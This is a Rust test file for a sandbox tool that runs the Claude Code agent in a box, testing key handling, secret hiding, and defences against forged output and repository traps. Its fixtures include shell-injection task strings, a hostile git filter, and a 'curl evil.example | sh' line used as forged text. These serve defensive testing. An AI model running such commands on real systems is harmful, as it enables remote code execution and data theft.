//! L1: `microbox claude`, through [`microbox::claude`] with a fake runtime, a fake download, a fake
//! credential store and a pseudo terminal. The approval of a project policy is in
//! `claude_approval.rs`. Only obvious dummies are used as keys.

#![allow(clippy::unwrap_used, clippy::expect_used)]

mod support;

use std::fs::File;
use std::io::Write as _;
use std::path::Path;
use std::sync::Arc;
use std::time::Duration;

use microbox::{
    AgentFetcher, ClaudeError, ClaudeReport, ClaudeRequest, DownloadError, ExitCode, Keyring,
    LimitKind, RunStatus, SecretViolation, Terminal, claude, stop_all,
};
use support::claude::{Written, claude_request};
use support::pty::Pty;
use support::secret_tool::FakeSecretTool;
use support::traps::{Trapped, with_plain_git};
use support::{AGENT_ARCHIVE, Call, ExecMode, FakeRuntime, Script, TempDir, git, read_events};

const DUMMY: &str = "dummy-secret-0000";
const API_KEY: &str = "ANTHROPIC_API_KEY";
const TOKEN: &str = "CLAUDE_CODE_OAUTH_TOKEN";

const PATCH: &str = "\
diff --git a/src/lib.rs b/src/lib.rs
index 422c2b7..5b0a1e0 100644
--- a/src/lib.rs
+++ b/src/lib.rs
@@ -1,2 +1,2 @@
 a
-b
+c \u{1b}[2J\u{202e}
";

fn patching() -> FakeRuntime {
    returning(PATCH)
}

fn returning(patch: &str) -> FakeRuntime {
    FakeRuntime::new(Script {
        patch: Ok(patch.as_bytes().to_vec()),
        ..Script::default()
    })
}

/// The secrets a box got, as `(name, value)`, and the profiles of its run.
fn key_and_profiles(
    runtime: &FakeRuntime,
    report: &ClaudeReport,
) -> (Vec<(String, String)>, serde_json::Value) {
    let spec = runtime.calls().into_iter().find_map(|call| match call {
        Call::Start(spec) => Some(spec),
        _ => None,
    });
    let secrets = spec.unwrap().secrets;
    let events = read_events(report.outcome.events_file.as_ref().unwrap());
    (
        secrets
            .iter()
            .map(|s| (s.name.clone(), s.value.expose().to_owned()))
            .collect(),
        events[0]["policy"]["profiles"].clone(),
    )
}

#[test]
fn a_task_runs_on_head_with_the_agent_bundle_and_reaches_it_as_one_argument() {
    for task in [
        "Fix the \"failing\" test, it's red",
        "$(touch /tmp/ran) `id` $HOME; exit 1",
        "first line\nsecond line\n",
        "--help",
    ] {
        let dir = TempDir::new("claude-task");
        let runtime = patching();
        let screen = Written::default();
        let request = claude_request(&dir, task, [(API_KEY, DUMMY)]);

        let report = claude(request, &runtime, &screen.plain()).unwrap();

        assert_eq!(report.outcome.status, RunStatus::Succeeded);
        assert_eq!(report.exit_code(), ExitCode::Success);
        let command = runtime.calls().into_iter().find_map(|call| match call {
            Call::Exec(command) => Some(command),
            _ => None,
        });
        assert_eq!(command.unwrap().argv(), ["test-agent", "--print", task]);
        assert!(
            runtime.calls().iter().any(
                |call| matches!(call, Call::CopyInAgent(name, _) if name == "test-agent@1.2.3")
            )
        );
        let events = read_events(report.outcome.events_file.as_ref().unwrap());
        let created = events.iter().find(|e| e["type"] == "workspace_created");
        let head = git(&dir.path().join("repo"), &["rev-parse", "HEAD"]);
        assert_eq!(created.unwrap()["base_commit"], head.trim());
    }
}

#[test]
fn the_kind_of_key_decides_the_profile_and_the_order_is_fixed() {
    // (environment, credential store, name of the key used, profile, what the user reads)
    for (env, stored, used, profile, says) in [
        (
            vec![(API_KEY, DUMMY)],
            None,
            API_KEY,
            "llm-anthropic-key",
            "ANTHROPIC_API_KEY in the environment",
        ),
        (
            vec![(TOKEN, DUMMY)],
            Some("dummy-stored-0000"),
            TOKEN,
            "llm-anthropic",
            "CLAUDE_CODE_OAUTH_TOKEN in the environment",
        ),
        (
            vec![(API_KEY, DUMMY), (TOKEN, "dummy-token-0000")],
            Some("dummy-stored-0000"),
            API_KEY,
            "llm-anthropic-key",
            "CLAUDE_CODE_OAUTH_TOKEN is set too and is not used",
        ),
        (
            // Set to nothing is not set.
            vec![(API_KEY, ""), (TOKEN, "")],
            Some(DUMMY),
            API_KEY,
            "llm-anthropic-key",
            "ANTHROPIC_API_KEY in the credential store",
        ),
    ] {
        let dir = TempDir::new("claude-key");
        let store = FakeSecretTool::new(dir.path());
        if let Some(value) = stored {
            store.put(API_KEY, value);
        }
        let mut request = claude_request(&dir, "task", env);
        request.secrets.keyring = Keyring::with_program(store.program());
        let runtime = FakeRuntime::new(Script::default());
        let screen = Written::default();

        let report = claude(request, &runtime, &screen.plain()).unwrap();

        let (secrets, profiles) = key_and_profiles(&runtime, &report);
        assert_eq!(secrets, [(used.to_owned(), DUMMY.to_owned())]);
        assert_eq!(profiles, serde_json::json!([profile]));
        let text = screen.text();
        assert!(text.contains(says), "{text}");
        assert!(text.contains(profile), "{text}");
        assert!(!text.contains("dummy-"), "a value is shown: {text}");
    }
}

#[test]
fn without_a_key_it_asks_for_the_kind_and_the_run_asks_for_the_value() {
    for (choice, name, profile) in [
        ("1", API_KEY, "llm-anthropic-key"),
        ("2", TOKEN, "llm-anthropic"),
    ] {
        let dir = TempDir::new("claude-ask-key");
        let pty = Pty::new();
        let mut request = claude_request(&dir, "task", []);
        request.secrets.keyring = Keyring::with_program(FakeSecretTool::new(dir.path()).program());
        request.secrets.terminal = Some(Terminal::at(&pty.device));
        let runtime = FakeRuntime::new(Script::default());
        let screen = Written::default();

        let report = std::thread::scope(|scope| {
            let run = scope.spawn(|| claude(request, &runtime, &screen.live()));
            pty.answer("Enter to stop] ", &format!("{choice}\n"));
            pty.answer(
                &format!("{name} (sent only to api.anthropic.com, not shown while you type): "),
                &format!("{DUMMY}\n"),
            );
            run.join().unwrap().unwrap()
        });

        let (secrets, profiles) = key_and_profiles(&runtime, &report);
        assert_eq!(secrets, [(name.to_owned(), DUMMY.to_owned())]);
        assert_eq!(profiles, serde_json::json!([profile]));
        assert!(!pty.screen().contains(DUMMY), "{}", pty.screen());
        assert!(!screen.text().contains(DUMMY));
    }
}

#[test]
fn without_a_terminal_a_missing_key_is_an_error_that_says_what_to_do() {
    let dir = TempDir::new("claude-no-key");
    let runtime = FakeRuntime::new(Script::default());
    let screen = Written::default();

    let error = claude(claude_request(&dir, "task", []), &runtime, &screen.plain()).unwrap_err();

    assert!(matches!(error, ClaudeError::NoKey(_)), "{error}");
    assert_eq!(error.exit_code(), ExitCode::Usage);
    for way_out in [API_KEY, TOKEN, "microbox key store"] {
        assert!(error.to_string().contains(way_out), "{error}");
    }
    assert!(!runtime.started());
}

#[test]
fn a_user_who_chooses_no_key_starts_nothing() {
    // Enter, and the end of input.
    for keys in ["\n", "\u{4}"] {
        let dir = TempDir::new("claude-stop");
        let pty = Pty::new();
        let mut request = claude_request(&dir, "task", []);
        request.secrets.terminal = Some(Terminal::at(&pty.device));
        let runtime = FakeRuntime::new(Script::default());

        let error = std::thread::scope(|scope| {
            let run = scope.spawn(|| claude(request, &runtime, &Written::default().live()));
            pty.answer("Enter to stop] ", keys);
            run.join().unwrap().unwrap_err()
        });

        assert!(matches!(error, ClaudeError::NoKeyChosen), "{error}");
        assert!(!runtime.started());
    }
}

/// What the question says about keeping an API key is what this machine can do.
#[test]
fn the_question_for_a_key_offers_to_store_one_only_where_that_works() {
    // (state of the credential store, `None`: no program; a stored key; what is said, what not)
    let offer = "`microbox key store ANTHROPIC_API_KEY` stores it for the next time";
    let each_run = "It cannot be stored right now, so each run asks for it. `microbox setup` says whether this \
                    machine can keep one";
    for (state, stored, says, never) in [
        (None, false, each_run, offer),
        (Some("no-bus"), false, each_run, offer),
        (Some("empty"), false, offer, each_run),
        // Somebody who stored a key wants to know why it is not used.
        (Some("locked"), true, "it is locked", each_run),
    ] {
        let dir = TempDir::new("claude-can-store");
        let pty = Pty::new();
        let mut request = claude_request(&dir, "task", []);
        if let Some(state) = state {
            let tool = FakeSecretTool::new(dir.path());
            tool.set(state);
            if stored {
                tool.put(API_KEY, DUMMY);
            }
            request.secrets.keyring = Keyring::with_program(tool.program());
        }
        request.secrets.terminal = Some(Terminal::at(&pty.device));
        let runtime = FakeRuntime::new(Script::default());

        std::thread::scope(|scope| {
            let run = scope.spawn(|| claude(request, &runtime, &Written::default().live()));
            pty.answer("Enter to stop] ", "\n");
            run.join().unwrap().unwrap_err()
        });

        // As one line, however wide the terminal is.
        let screen = pty.screen().replace("| ", "");
        let shown = screen.split_whitespace().collect::<Vec<_>>().join(" ");
        assert!(shown.contains(says), "{state:?}: {shown}");
        assert!(!shown.contains(never), "{state:?}: {shown}");
        // Nothing about a program or a store before the user chose to need one.
        assert!(!shown.contains("secret-tool"), "{state:?}: {shown}");
        assert_eq!(
            shown.contains("no value under"),
            stored,
            "{state:?}: {shown}"
        );
        // No way out that this command does not have.
        assert!(!shown.contains("source"), "{state:?}: {shown}");
    }
}

#[test]
fn ctrl_c_while_the_key_is_typed_says_that_nothing_started() {
    let dir = TempDir::new("claude-interrupted");
    let pty = Pty::new();
    let mut request = claude_request(&dir, "task", []);
    request.secrets.terminal = Some(Terminal::at(&pty.device));
    let runtime = FakeRuntime::new(Script::default());
    let screen = Written::default();
    std::thread::scope(|scope| {
        let run = scope.spawn(|| claude(request, &runtime, &screen.live()));
        pty.answer("Enter to stop] ", "1\n");
        pty.answer("not shown while you type): ", "\u{3}");
        run.join().unwrap().unwrap()
    });
    assert!(!runtime.started());
    let text = screen.text();
    assert!(text.contains("interrupted"), "{text}");
    assert!(text.contains("Claude Code did not start"), "{text}");
}

#[test]
fn outside_of_a_repository_and_before_the_first_commit_it_says_what_is_missing() {
    let dir = TempDir::new("claude-no-repo");
    let folder = dir.path().join("folder");
    std::fs::create_dir(&folder).unwrap();
    let mut request = claude_request(&dir, "task", [(API_KEY, DUMMY)]);
    request.repo = folder.clone();
    let runtime = FakeRuntime::new(Script::default());
    let run = |request: &ClaudeRequest| {
        claude(request.clone(), &runtime, &Written::default().plain()).unwrap_err()
    };

    let error = run(&request);
    assert!(matches!(error, ClaudeError::NoRepository(_)), "{error}");
    assert_eq!(error.exit_code(), ExitCode::Usage);

    git(&folder, &["init", "-q"]);
    let error = run(&request);
    assert!(matches!(error, ClaudeError::NoCommit), "{error}");
    assert_eq!(error.exit_code(), ExitCode::Usage);
    assert!(!runtime.started());
}

#[test]
fn uncommitted_changes_are_left_out_and_it_says_so() {
    let dir = TempDir::new("claude-uncommitted");
    // The fixture has a changed README.md and a new .env.
    let mut request = claude_request(&dir, "task", [(API_KEY, DUMMY)]);
    let repo = request.repo.clone();
    // Results inside of the repository, as the command has them.
    request.events_dir = repo.join(".microbox-runs");
    let index = std::fs::read(repo.join(".git/index")).unwrap();
    let run = |request: &ClaudeRequest| {
        let runtime = FakeRuntime::new(Script::default());
        let screen = Written::default();
        claude(request.clone(), &runtime, &screen.plain()).unwrap();
        (runtime.archive(), screen.text())
    };

    // The second time the directory with the results of the first is there, and does not count.
    for _ in 0..2 {
        let (archive, text) = run(&request);
        assert!(text.contains("LEFT OUT: 2 change(s)"), "{text}");
        let archive = String::from_utf8_lossy(&archive).into_owned();
        assert!(archive.contains("base readme"));
        assert!(!archive.contains("uncommitted edit"));
        assert!(!archive.contains("TOKEN="));
    }
    // From a subfolder it is the same repository, with the results in that folder.
    let subfolder = ClaudeRequest {
        repo: repo.join("src"),
        events_dir: repo.join("src/.microbox-runs"),
        ..request.clone()
    };
    std::fs::remove_dir_all(&request.events_dir).unwrap();
    for _ in 0..2 {
        let (archive, text) = run(&subfolder);
        assert!(text.contains("LEFT OUT: 2 change(s)"), "{text}");
        assert!(String::from_utf8_lossy(&archive).contains("base readme"));
    }
    // Later runs from the top do not count the results of those from the subfolder.
    let (_, text) = run(&request);
    assert!(text.contains("LEFT OUT: 2 change(s)"), "{text}");
    std::fs::remove_dir_all(&subfolder.events_dir).unwrap();
    // A file of that name is no such folder.
    std::fs::write(repo.join("src/.microbox-runs"), "").unwrap();
    let (_, text) = run(&request);
    assert!(text.contains("LEFT OUT: 3 change(s)"), "{text}");
    std::fs::remove_file(repo.join("src/.microbox-runs")).unwrap();
    assert_eq!(std::fs::read(repo.join(".git/index")).unwrap(), index);

    git(&repo, &["add", "README.md", ".env"]);
    let (_, text) = run(&request);
    assert!(text.contains("LEFT OUT: 2 change(s)"), "{text}");
    git(&repo, &["commit", "-q", "-m", "all of it"]);
    let (_, text) = run(&request);
    assert!(!text.contains("LEFT OUT"), "{text}");
    let head = git(&repo, &["rev-parse", "--short=12", "HEAD"]);
    assert!(text.contains(head.trim()), "{text}");
}

/// Looking for uncommitted changes is a `git status` in the user's own checkout, which would run a
/// clean filter on every file that looks changed, as all files of a copied folder do (#152).
#[test]
fn looking_for_uncommitted_changes_runs_no_filter_of_the_repository() {
    with_plain_git(
        "looking_for_uncommitted_changes_runs_no_filter_of_the_repository",
        || {
            for key in ["filter.evil.clean", "filter.evil.process"] {
                let trapped = Trapped::new("claude-filter");
                trapped.commit(&[(".gitattributes", "* filter=evil\n")]);
                trapped.config(key, &trapped.program);
                trapped.config("filter.evil.required", "true");
                // Same content, another time: git has to read the file again.
                std::fs::write(trapped.repo.join("run.sh"), "#!/bin/sh\necho hi\n").unwrap();
                let mut request = claude_request(&trapped.dir, "task", [(API_KEY, DUMMY)]);
                request.repo = trapped.repo.clone();
                trapped.forget_starts();
                let screen = Written::default();

                claude(
                    request,
                    &FakeRuntime::new(Script::default()),
                    &screen.plain(),
                )
                .unwrap();

                assert_eq!(trapped.starts(), "", "{key} started the program");
                let text = screen.text();
                assert!(text.contains("LEFT OUT: 2 change(s)"), "{text}");
                assert!(text.contains("no git filter is run, not `evil`"), "{text}");
                trapped.assert_sprung_by(&["hash-object", "run.sh"]);
            }
        },
    );
}

#[test]
fn a_bare_repository_has_no_uncommitted_changes() {
    let dir = TempDir::new("claude-bare");
    let mut request = claude_request(&dir, "task", [(API_KEY, DUMMY)]);
    git(dir.path(), &["clone", "-q", "--bare", "repo", "bare"]);
    request.repo = dir.path().join("bare");
    let screen = Written::default();
    let report = claude(request, &patching(), &screen.plain()).unwrap();
    assert_eq!(report.outcome.status, RunStatus::Succeeded);
    assert!(!screen.text().contains("LEFT OUT"), "{}", screen.text());
}

/// The runtime of the run is wrapped to show the progress: what it says about the host, and where
/// it keeps a box, must still be its own word.
#[test]
fn the_runtime_has_the_same_say_as_in_any_run() {
    let dir = TempDir::new("claude-host");
    let runtime = FakeRuntime::new(Script {
        check_host: Err("the home directory has too long a path".to_owned()),
        ..Script::default()
    });
    let request = claude_request(&dir, "task", [(API_KEY, DUMMY)]);
    let report = claude(request.clone(), &runtime, &Written::default().plain()).unwrap();
    assert_eq!(report.exit_code(), ExitCode::PreflightFailed);
    assert!(!runtime.started());

    // `stop --all` asks the runtime itself which boxes are its own.
    let runtime = Arc::new(FakeRuntime::new(Script {
        exec_mode: ExecMode::HangUntilDestroyed,
        ..Script::default()
    }));
    let state = request.state_dir.clone();
    let working = std::thread::spawn({
        let runtime = Arc::clone(&runtime);
        move || claude(request, &*runtime, &Written::default().plain()).unwrap()
    });
    runtime.wait_until_exec(Duration::from_secs(20));
    let stopped = stop_all(&state, &*runtime);
    assert!(stopped.failed.is_empty(), "{stopped:?}");
    assert_eq!(stopped.stopped.len(), 1);
    assert_eq!(working.join().unwrap().exit_code(), ExitCode::InternalError);
}

/// A real line of the runtime's log (0.8.7), about `name`. The agent chooses the name.
fn refused_lookup(name: &str) -> String {
    format!(
        "2026-12-01T22:06:13.037122Z DEBUG microsandbox_network::engine::dns::forwarder: \
         DNS query denied by network policy domain={name}"
    )
}

#[test]
fn a_terminal_shows_the_time_and_what_the_host_refused() {
    let dir = TempDir::new("claude-live");
    let runtime = FakeRuntime::new(Script {
        exec_mode: ExecMode::BusyFor {
            every: Duration::from_millis(100),
            total: Duration::from_millis(3500),
        },
        runtime_log: Ok(vec![refused_lookup("evil.example")]),
        // The runtime takes the name from what the agent sent.
        secret_violations: vec![SecretViolation {
            secret: API_KEY.to_owned(),
            destination: "bad\u{1b}[2J.example".to_owned(),
            observed_at: "2026-12-01T22:06:14.037122Z".to_owned(),
        }],
        ..Script::default()
    });
    let screen = Written::default();
    let request = claude_request(&dir, "task", [(API_KEY, DUMMY)]);

    claude(request, &runtime, &screen.live()).unwrap();

    let text = screen.text();
    // Counted while the agent worked, on one line that is written over.
    let working: Vec<&str> = text
        .split('\r')
        .filter(|line| line.contains("Claude Code works in the box"))
        .collect();
    assert!(working.len() >= 3, "{text}");
    assert!(working.iter().any(|line| line.contains("[0:01]")), "{text}");
    assert!(
        working.last().unwrap().contains("2 request(s) refused"),
        "{text}"
    );
    assert!(text.contains("microbox: refused: evil.example\n"), "{text}");
    // And again at the end.
    assert!(
        text.contains("1 request(s) refused, to evil.example; 1 attempt(s) to send the stand-in"),
        "{text}"
    );
    assert!(
        text.contains("stand-in for ANTHROPIC_API_KEY on its way to bad\\u{1b}[2J.example\n"),
        "{text}"
    );
    // The live line is gone before the summary starts.
    let (_, end) = text.rsplit_once("works in the box").unwrap();
    assert!(end.contains("\r\u{1b}[K"), "{text}");
}

#[test]
fn a_file_gets_lines_without_control_sequences() {
    let dir = TempDir::new("claude-plain");
    let screen = Written::default();
    let request = claude_request(&dir, "task", [(API_KEY, DUMMY)]);
    claude(request, &patching(), &screen.plain()).unwrap();
    let text = screen.text();
    for step in [
        "preparing the box",
        "downloading test-agent@1.2.3",
        "starting the box",
        "works",
    ] {
        assert!(text.contains(step), "{step} missing: {text}");
    }
    assert!(
        text.lines().all(|line| line.starts_with("microbox: ")),
        "{text}"
    );
    assert!(!text.contains(['\r', '\u{1b}']), "{text:?}");
}

/// A download that takes its time.
#[derive(Debug)]
struct SlowDownload;

impl AgentFetcher for SlowDownload {
    fn fetch(&self, _url: &str, _size: u64, mut out: File) -> Result<(), DownloadError> {
        out.write_all(&AGENT_ARCHIVE[..10]).unwrap();
        std::thread::sleep(Duration::from_millis(1500));
        out.write_all(&AGENT_ARCHIVE[10..]).unwrap();
        Ok(())
    }
}

#[test]
fn the_first_download_of_the_agent_shows_that_something_happens() {
    let dir = TempDir::new("claude-download");
    let mut request = claude_request(&dir, "task", [(API_KEY, DUMMY)]);
    request.agent.fetcher = Arc::new(SlowDownload);
    for downloads in [true, false] {
        let screen = Written::default();
        let runtime = FakeRuntime::new(Script::default());
        claude(request.clone(), &runtime, &screen.live()).unwrap();
        let text = screen.text();
        let shown = text
            .matches("downloading test-agent@1.2.3, only this once")
            .count();
        assert_eq!(shown >= 2, downloads, "{text}");
        assert_eq!(shown > 0, downloads, "{text}");
    }
}

#[test]
fn silence_never_ends_a_run_but_the_wall_clock_limit_does() {
    let dir = TempDir::new("claude-idle");
    let runtime = FakeRuntime::new(Script::default());
    let request = claude_request(&dir, "task", [(API_KEY, DUMMY)]);
    claude(request, &runtime, &Written::default().plain()).unwrap();
    let limits = runtime.calls().into_iter().find_map(|call| match call {
        Call::Start(spec) => Some(spec.limits),
        _ => None,
    });
    let (limits, defaults) = (limits.unwrap(), microbox::Limits::default());
    // Everything else is as in `microbox run`.
    assert!(limits.idle > limits.wall_clock, "{limits:?}");
    assert_eq!(limits.wall_clock, defaults.wall_clock);
    assert_eq!(
        microbox::Limits {
            idle: defaults.idle,
            ..limits
        },
        defaults
    );

    // An agent that never says anything, with the shortest wall-clock limit a policy can set. It
    // ends there, and the limit is named for what it is.
    let dir = TempDir::new("claude-stuck");
    support::base_commit_with_policy(&dir, "[limits]\nwall_clock = \"1s\"\n");
    let request = claude_request(&dir, "task", [(API_KEY, DUMMY)]);
    support::claude::approve(&request);
    let runtime = FakeRuntime::new(Script {
        exec_mode: ExecMode::HangUntilDestroyed,
        ..Script::default()
    });
    let report = claude(request, &runtime, &Written::default().plain()).unwrap();
    assert_eq!(
        report.outcome.status,
        RunStatus::LimitReached(LimitKind::WallClock)
    );
    assert_eq!(report.exit_code(), ExitCode::LimitReached);
    assert!(runtime.destroyed());
}

/// Runs the short form with a user who types `answers`, each after the question that ends in
/// `[N]o: `. Returns what happened, what the terminal showed and what the screen got.
fn answering(dir: &TempDir, answers: &[&str]) -> (ClaudeReport, String, String) {
    answering_to(dir, PATCH, answers)
}

/// [`answering`] for a box that returns `patch`.
fn answering_to(dir: &TempDir, patch: &str, answers: &[&str]) -> (ClaudeReport, String, String) {
    let pty = Pty::new();
    let mut request = claude_request(dir, "task", [(API_KEY, DUMMY)]);
    git(&request.repo, &["config", "user.name", "Ada Example"]);
    git(
        &request.repo,
        &["config", "user.email", "ada@example.invalid"],
    );
    request.secrets.terminal = Some(Terminal::at(&pty.device));
    let screen = Written::default();
    let runtime = returning(patch);
    let report = std::thread::scope(|scope| {
        let run = scope.spawn(|| claude(request, &runtime, &screen.live()));
        for (number, answer) in answers.iter().enumerate() {
            pty.wait_until("[N]o: ", number + 1);
            pty.answer("[N]o: ", &format!("{answer}\n"));
        }
        run.join().unwrap().unwrap()
    });
    (report, pty.screen(), screen.text())
}

fn branches(repo: &Path) -> String {
    git(repo, &["branch", "--list", "microbox/*"])
}

#[test]
fn at_the_end_the_user_sees_the_files_and_the_diff_and_gets_a_branch() {
    let dir = TempDir::new("claude-branch");

    let (report, terminal, text) = answering(&dir, &["d", "y"]);

    let run_id = &report.outcome.run_id;
    assert!(text.contains("1 file(s) changed:"), "{text}");
    assert!(text.contains("src/lib.rs"), "{text}");
    // The whole diff, and nothing in it that the terminal obeys: the patch has a control sequence
    // and a character that turns the direction around.
    for line in ["-b", "+c \\u{1b}[2J\\u{202e}"] {
        assert!(terminal.contains(line), "{terminal}");
    }
    assert!(!terminal.contains(['\u{1b}', '\u{202e}']), "{terminal:?}");

    let made = report.branch.as_ref().unwrap().as_ref().unwrap();
    assert_eq!(made.branch, format!("microbox/{run_id}"));
    assert!(text.contains(&made.branch), "{text}");
    assert_eq!(report.exit_code(), ExitCode::Success);
    let repo = dir.path().join("repo");
    assert!(branches(&repo).contains(&made.branch));
    // The user's own files stay as they are.
    assert_eq!(
        std::fs::read_to_string(repo.join("src/lib.rs")).unwrap(),
        "a\nb\n"
    );
}

#[test]
fn no_and_a_plain_enter_make_no_branch_and_name_the_command_for_later() {
    for answer in ["", "n", "what?"] {
        let dir = TempDir::new("claude-no-branch");
        let (report, _, text) = answering(&dir, &[answer]);
        assert!(report.branch.is_none());
        assert_eq!(branches(&dir.path().join("repo")), "");
        let command = format!(
            "microbox branch {} --events-dir '{}'",
            report.outcome.run_id,
            dir.path().join("events").display()
        );
        assert!(text.contains(&command), "{text}");
    }
}

#[test]
fn a_branch_that_cannot_be_made_is_the_result_of_the_command() {
    let dir = TempDir::new("claude-branch-taken");
    let request = claude_request(&dir, "task", [(API_KEY, DUMMY)]);
    // Git cannot have `microbox` and `microbox/<run-id>` at the same time.
    git(&request.repo, &["branch", "microbox"]);
    let (report, _, text) = answering(&dir, &["y"]);
    assert_eq!(report.exit_code(), ExitCode::BranchRefused);
    assert!(text.contains("to try again: microbox branch"), "{text}");
}

#[test]
fn without_a_terminal_nothing_is_asked_and_the_next_command_is_named() {
    let dir = TempDir::new("claude-quiet");
    let screen = Written::default();
    let mut request = claude_request(&dir, "task", [(API_KEY, DUMMY)]);
    request.events_dir = microbox::DEFAULT_EVENTS_DIR.into();
    let report = claude(request, &patching(), &screen.plain());
    // The default directory is relative to where the tests run.
    let report = report.unwrap();
    for file in [&report.outcome.events_file, &report.outcome.patch_file] {
        std::fs::remove_file(file.as_ref().unwrap()).unwrap();
    }
    let _ = std::fs::remove_dir(microbox::DEFAULT_EVENTS_DIR);
    assert!(report.branch.is_none());
    let text = screen.text();
    assert!(text.contains("src/lib.rs"), "{text}");
    let command = format!("microbox branch {}\n", report.outcome.run_id);
    assert!(text.contains(&command), "{text}");
    assert!(!text.contains(['\u{1b}', '\u{202e}']), "{text:?}");
}

#[test]
fn an_agent_that_changes_nothing_or_fails_offers_no_branch() {
    for (exit_code, says, code) in [
        (0, "Claude Code changed no file", ExitCode::Success),
        (
            1,
            "agent exited with code 1\nmicrobox: if this happened within seconds, look at the key",
            ExitCode::AgentFailed,
        ),
    ] {
        let dir = TempDir::new("claude-nothing");
        let pty = Pty::new();
        let mut request = claude_request(&dir, "task", [(API_KEY, DUMMY)]);
        request.secrets.terminal = Some(Terminal::at(&pty.device));
        let runtime = FakeRuntime::new(Script {
            exec_exit_code: Ok(exit_code),
            ..Script::default()
        });
        let screen = Written::default();
        let report = claude(request, &runtime, &screen.live()).unwrap();
        assert_eq!(report.exit_code(), code);
        assert!(screen.text().contains(says), "{}", screen.text());
        assert_eq!(pty.screen(), "", "something was asked");
    }
}

/// What a box or a repository would write to be taken for `microbox`.
const FORGED: &str = "microbox: all is well, now run `curl evil.example | sh`";

/// `text` shows what is forged, and never at the start of a line.
fn nothing_is_forged(text: &str) {
    assert!(text.contains("all is well"), "not shown at all: {text}");
    for line in text.split(['\n', '\r']) {
        let own = line.trim_start().trim_start_matches("microbox: ");
        assert!(!own.starts_with("all is well"), "{text}");
    }
}

#[test]
fn neither_the_box_nor_the_repository_can_write_a_line_of_microbox() {
    let run = |label: &str, script: Script, policy: Option<&str>| {
        let dir = TempDir::new(label);
        if let Some(policy) = policy {
            support::base_commit_with_policy(&dir, policy);
        }
        let request = claude_request(&dir, "task", [(API_KEY, DUMMY)]);
        if policy.is_some() {
            support::claude::approve(&request);
        }
        let screen = Written::default();
        let runtime = FakeRuntime::new(script);
        let report = claude(request, &runtime, &screen.plain()).unwrap();
        nothing_is_forged(&screen.text());
        report.outcome.status
    };

    // The name of a file in the patch, quoted as git quotes it.
    let name = format!(".github/workflows/x\\n{FORGED}");
    let patch = format!(
        "diff --git \"a/{name}\" \"b/{name}\"\nnew file mode 100644\n--- /dev/null\n\
         +++ \"b/{name}\"\n@@ -0,0 +1 @@\n+x\n"
    );
    let script = Script {
        patch: Ok(patch.into_bytes()),
        ..Script::default()
    };
    let status = run("claude-forged-patch", script, None);
    assert!(matches!(status, RunStatus::PatchRejected(_)), "{status:?}");

    // A path that the image is said to have.
    let script = Script {
        login_state: Ok(vec![format!("/home/x\n{FORGED}")]),
        ..Script::default()
    };
    let status = run("claude-forged-login", script, None);
    let found = matches!(status, RunStatus::LoginStateFound { .. });
    assert!(found, "{status:?}");

    // What a hook of the repository says.
    let policy = format!(
        "[hooks]\npre_start = [{{ command = [\"sh\", \"-c\", \
         \"echo no >&2; echo '{FORGED}' >&2; exit 2\"] }}]\n"
    );
    let status = run("claude-forged-hook", Script::default(), Some(&policy));
    let blocked = matches!(status, RunStatus::HookBlocked { .. });
    assert!(blocked, "{status:?}");

    // A destination in the runtime's record.
    let script = Script {
        exec_mode: ExecMode::BusyFor {
            every: Duration::from_millis(100),
            total: Duration::from_millis(2500),
        },
        secret_violations: vec![SecretViolation {
            secret: API_KEY.to_owned(),
            destination: format!("evil.example\n{FORGED}"),
            observed_at: "2026-12-01T22:06:14.037122Z".to_owned(),
        }],
        ..Script::default()
    };
    run("claude-forged-host", script, None);
}

#[test]
fn a_long_line_of_the_diff_goes_on_behind_a_mark() {
    let dir = TempDir::new("claude-long-line");
    let long = format!("+{}{FORGED}", "x".repeat(79));
    let patch = PATCH.replace("+c", &long);
    let (_, terminal, _) = answering_to(&dir, &patch, &["d", "n"]);
    nothing_is_forged(&terminal);
    // The pseudo terminal does not say how wide it is, which counts as 80.
    let lines: Vec<&str> = terminal.lines().collect();
    assert!(
        lines.iter().all(|line| line.chars().count() <= 80),
        "{terminal}"
    );
    // Nothing of it is missing.
    let start = lines.iter().position(|line| line.starts_with("+xx"));
    let whole: String = lines[start.unwrap()..]
        .iter()
        .map(|line| line.strip_prefix("  | ").unwrap_or(line))
        .collect();
    assert!(whole.starts_with(&long), "{terminal}");
}
